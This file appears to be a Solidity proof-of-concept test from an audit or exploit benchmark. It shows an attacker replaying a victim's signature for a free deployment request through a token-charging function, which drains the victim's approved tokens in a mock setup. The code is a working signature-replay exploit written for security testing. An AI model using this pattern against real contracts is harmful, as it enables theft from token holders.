// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L15_r2 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant COST = 100;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);

        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory serverURL = "server";

        // Victim signs a free deployment-request digest (as for createProjectIDAndDeploymentRequestWithSig)
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 before = mockToken.balanceOf(victim);

        // Attacker replays the same signature through the token-charging entry point
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), serverURL, address(mockToken), sig);

        assertEq(before - mockToken.balanceOf(victim), COST, "victim not charged");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
